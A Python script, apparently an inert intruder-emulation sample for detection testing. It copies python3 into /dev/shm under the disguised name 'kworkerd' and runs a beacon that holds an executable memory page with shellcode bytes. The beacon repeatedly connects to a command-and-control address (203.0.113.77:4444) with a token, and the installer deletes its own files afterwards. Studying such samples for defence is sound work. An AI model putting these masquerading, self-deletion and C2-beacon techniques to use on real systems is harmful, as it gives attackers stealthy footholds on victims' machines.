#!/usr/bin/env python3
"""What the intruder fetched and ran. Inert: it starts one process that says hello to an
address every few seconds and holds a page of memory, then removes its own files."""
import os
import shutil
import subprocess
import sys
import time

HERE = '/dev/shm/.cache'
BEACON = r'''
import mmap, os, socket, time
page = mmap.mmap(-1, 4096, prot=mmap.PROT_READ | mmap.PROT_WRITE | mmap.PROT_EXEC,
                 flags=mmap.MAP_PRIVATE | mmap.MAP_ANONYMOUS)
page.write(b"\x90" * 32 + bytes.fromhex("4831c04889c74889c6b03c0f05") + b"\x00" * 19
           + b"STAGE2|campaign=ridgeline-q1|operator=harborlight|build=7d41\x00")
link = None
while True:
    try:
        if link is None:
            link = socket.create_connection((os.environ["C2_HOST"], int(os.environ["C2_PORT"])), timeout=10)
        link.sendall(b"beacon " + os.environ["C2_TOKEN"].encode() + b"\n")
    except OSError:
        link = None
    time.sleep(5)
'''

if '--install' in sys.argv:
    shutil.copy('/usr/bin/python3', HERE + '/kworkerd')
    with open(HERE + '/beacon.py', 'w') as script:
        script.write(BEACON)
    environment = dict(os.environ, C2_HOST='203.0.113.77', C2_PORT='4444',
                       C2_TOKEN='tok_9f31c7a2d4e85b60', CAMPAIGN='ridgeline-q1')
    subprocess.Popen([HERE + '/kworkerd', HERE + '/beacon.py'], env=environment, cwd=HERE,
                     stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    time.sleep(4)
    os.unlink(HERE + '/kworkerd')
    os.unlink(HERE + '/beacon.py')
    while True:
        time.sleep(60)
